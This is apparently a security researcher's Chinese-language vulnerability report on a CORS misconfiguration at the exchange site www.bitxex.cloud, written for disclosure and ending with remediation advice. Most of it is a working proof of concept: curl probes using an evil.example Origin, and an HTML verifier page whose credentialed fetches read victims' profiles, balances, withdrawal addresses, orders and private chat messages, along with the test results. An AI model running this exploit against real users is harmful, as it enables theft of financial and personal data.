# BitXEX（www.bitxex.cloud）CORS 任意 Origin 反射 + 允许凭证 → 跨源静默读取账户、资金与聊天数据

## 结论
网关对任意 Origin（含 `null`、任意第三方域）原样回显 `Access-Control-Allow-Origin`，并恒返回
`Access-Control-Allow-Credentials: true`、`Access-Control-Expose-Headers: Set-Cookie`，预检放行
`authorization / device / sign` 头与 POST 等写方法。由于登录态是前端 JS 写入的
`token=<RS256 JWT>` cookie（`domain=.bitxex.cloud; secure; SameSite=None;`，**非 HttpOnly**），
任意恶意网页可用 `fetch(..., {credentials:'include'})` 读走已登录访客的账户资料、余额、提币地址、账单、订单列表，
以及聊天服务 `/chat/u/**` 的会话列表与完整消息正文。

## 0. 前置
- 配置层判定：无需任何账号 / Cookie。
- 端到端读取：受害者已在 www.bitxex.cloud 登录（`token` cookie 存在且归属 `.bitxex.cloud`），并访问验证者页面。
- 执行机有系统代理时：`curl --noproxy '*'` 直连（走代理会改写 Origin 或剥离 CORS 头 → 假阴性）；
  域名被出口拦截时用 `--resolve www.bitxex.cloud:443:<源站IP>` 或 `-H 'Host: www.bitxex.cloud'` 打源站。

## 1. 预检定性
```bash
curl -sS --noproxy '*' -D - -o /dev/null -X OPTIONS \
  'https://www.bitxex.cloud/uc/p/country/list' \
  -H 'Origin: https://evil.example' \
  -H 'Access-Control-Request-Method: GET' \
  -H 'Access-Control-Request-Headers: authorization,device,sign'
```
期望（已实测）：
```
HTTP/1.1 200
access-control-allow-origin: https://evil.example
access-control-allow-credentials: true
access-control-allow-headers: authorization, device, sign
access-control-expose-headers: Set-Cookie
```

## 2. 简单请求反射（含 null 源）
```bash
curl -sS --noproxy '*' -D - -o /dev/null -H 'Origin: https://evil.example' \
  'https://www.bitxex.cloud/uc/p/country/list'
#   -> 200, size=27008, ACAO 回显 https://evil.example, ACAC: true

curl -sS --noproxy '*' -D - -o /dev/null -H 'Origin: null' \
  'https://www.bitxex.cloud/pro/p/quotation/tickers'
#   -> 200, access-control-allow-origin: null, access-control-allow-credentials: true
```

## 3. 写方法预检放行
```bash
curl -sS --noproxy '*' -D - -o /dev/null -X OPTIONS \
  'https://www.bitxex.cloud/otc/advertising/list' \
  -H 'Origin: https://evil.example' \
  -H 'Access-Control-Request-Method: POST' \
  -H 'Access-Control-Request-Headers: authorization'
#   -> 200, access-control-allow-methods: POST, ACAC: true
```

## 4. 鉴权接口：CORS 头在鉴权之前下发
```bash
# 无凭证
curl -sS --noproxy '*' -D - -H 'Origin: https://evil.example' \
  'https://www.bitxex.cloud/pro/u/balance/list'
#   -> HTTP 403, Content-Length: 0
#      access-control-allow-origin: https://evil.example
#      access-control-allow-credentials: true
#   注意：403 是鉴权结果，CORS 头已发 → 不能据此判阴性

# 带已登录 token
curl -sS --noproxy '*' -D - -H 'Origin: http://127.0.0.1:18080' \
  -b "token=$TOK" 'https://www.bitxex.cloud/uc/u/user/infos'
#   -> 200, 671B, ACAO/ACAC/Expose-Headers 同上，body 为完整用户资料
```

## 5. 浏览器层实证（决定性一步）
前端 cookie 写法（main.js）：
```js
setSharedCookie(t,e){ document.cookie = `${t}=${e}; path=/; domain=${this.getMainDomain()}; secure; SameSite=None;` }
setTicAndUc(t){ this.token = t.token; this.setSharedCookie('token', t.token) }   // login/second 的 data.token = RS256 JWT
```
`context.cookies()` 回读：`{name:"token", domain:".bitxex.cloud", path:"/", httpOnly:false, secure:true, sameSite:"None"}`。

验证者页面（在 `http://127.0.0.1:<port>` 起静态服务，浏览器打开）：
```html
<script>
const T = 'https://www.bitxex.cloud';
const get = (p) => fetch(T + p, {credentials: 'include'})
  .then(async r => console.log(p, r.status, r.type, (await r.text()).slice(0, 300)));

(async () => {
  await get('/uc/u/user/infos');                  // 手机号 / userId / inviteCode / kycLevel / 安全状态
  await get('/pro/u/balance/list');               // 各币种余额 spotBalance
  await get('/pro/u/asset/analysis/overview');    // 资产总览 totalAsset
  await get('/pro/u/withdraw/address/list');      // 提币地址
  await get('/pro/u/balance/bill/spot');          // 资金账单
  await get('/pro/u/trade/order/list');           // 订单列表
})();
</script>
```
实测结果（Playwright chromium-1255）：上述请求全部 `status=200, type=cors`，返回本人数据；
在同一浏览器创建**无 cookie 的对照 context** 重发，`/uc/u/user/infos`、`/pro/u/balance/list`、
`/pro/u/asset/analysis/overview` 全部 403、空体。
自定义 `Authorization` 头的跨源 fetch（触发预检）同样 200 cors 读出资料。

## 6. 判据汇总（三条全中才算成立）
1. `OPTIONS` 预检逐字回显任意 `Origin`（含 `null`）+ `Access-Control-Allow-Credentials: true`；
2. 真实 `GET/POST` 响应同样回显（且 `Expose-Headers: Set-Cookie`）；
3. 会话载体可被跨站携带：`token` cookie 域为主域、`SameSite=None`、非 HttpOnly（浏览器层 `type=cors` 实测通过）。

## 7. 失败常见原因
- 走代理 → Origin 被改写、头被剥离：加 `--noproxy '*'`，必要时对源站 IP 复核。
- 把无 cookie 的 403 当阴性：CORS 头在鉴权之前已下发，判据看头不看 body。
- 验证者页用 `file://` / `about:blank`：Origin 为 `null`，浏览器通常不允许 null origin 携带凭证读响应；
  用 `http://127.0.0.1:<port>` 本地页面。
- cookie 属性不符（HttpOnly 无妨，但 `SameSite=Lax/Strict` 会阻断跨站自动带凭证；本目标为 None 放行）。
- 未登录就请求私有接口取证 → 只有 403。

## 8. 影响与边界
- 影响：任一恶意/被挂马网页可静默获取访客的手机号、userId、邀请码、KYC/安全状态、各币种余额、
  资产总览、提币地址、账单与订单列表。
- 未演示：资金转移（下单/提币仍需资金密码与 2FA）。
- 修复方向：固定 Origin 白名单（禁止反射与 `null`）、仅在白名单命中时回 `ACAC: true`、
  不再 `Expose-Headers: Set-Cookie`、token 改 HttpOnly + SameSite=Lax/Strict 或改为 Bearer 头存储。

## 9. 聊天服务 /chat/u/** 同一配置：跨源读取会话与完整消息（finding#328）
前端聊天 SPA 走同一网关，`/chat/u/**` 同样逐字回显 ACAO + `ACAC: true`，且 HTTP 层**仅凭 `Cookie: token=<JWT>` 即可认证**（不需要 Authorization 头或自定义头），因此第三方页面能直接读到私聊内容。

端点与实测（2026-11-18 15:25–15:55 UTC，Playwright headless Chromium 1255，验证者页 `http://127.0.0.1:18081/verifier.html`，fetch 均 `credentials:'include', mode:'cors'`）：
```
GET /chat/u/sessions                                 -> 200 / 710B
     含 [{"sessionId":1396,"targetProfile":{"tel":"<手机号>"},"sessionTitle":"<手机号>","lastMessageDigest":...}]
GET /chat/u/home                                     -> 200 / 1191B
GET /chat/u/messages/direct?peerTenantUserId=20216368&peerUserId=8217408&size=50
                                                     -> 200 / 1517B，含 {"messageId":"...","content":"<消息正文>","senderId":...}
GET /chat/u/users/20216368/card                       -> 200 / 358B
```
响应头：`Access-Control-Allow-Origin: http://127.0.0.1:18081`、`Access-Control-Allow-Credentials: true`，浏览器内 `r.text()` 可取全文。

curl 对照（证明 HTTP 层只看 cookie）：
```bash
curl -sS --noproxy '*' -H 'Cookie: token=<JWT>' 'https://www.bitxex.cloud/chat/u/home'            # 200
curl -sS --noproxy '*' -H 'Cookie: token=<JWT>' 'https://www.bitxex.cloud/chat/u/messages/direct?peerTenantUserId=20216368&peerUserId=8217408&size=50'   # 200 1517B 完整消息
```
写方法/任意头预检也放行（跨源不仅可读，理论上还能代受害者执行加好友/建群/撤回/删除等写操作；本次未实发写请求）：
```bash
curl -sS --noproxy '*' -D - -o /dev/null -X OPTIONS 'https://www.bitxex.cloud/chat/u/messages/direct' \
  -H 'Origin: http://127.0.0.1:18081' -H 'Access-Control-Request-Method: POST' \
  -H 'Access-Control-Request-Headers: content-type,x-custom-evil'
# -> 200, ACAO 回显, ACAC: true, allow-headers 原样回显 content-type,x-custom-evil
```
阴性对照：同一条 cookie 仅改 `sameSite=Lax`，或完全不带 cookie → 5 个请求全部 403 空体、`cookie_sent=False`。
唯一变量是 cookie 是否跨站自动携带，排除预检/ACAC 缺失造成的假象；浏览器需允许第三方 cookie（Chromium 1255 默认允许，禁用 3PC 的环境不可利用）。

判定：与第 1–7 节同一根因，但数据面更敏感（对端完整手机号 + 私聊正文），修复时应同时覆盖 `/chat/u/**` 前缀。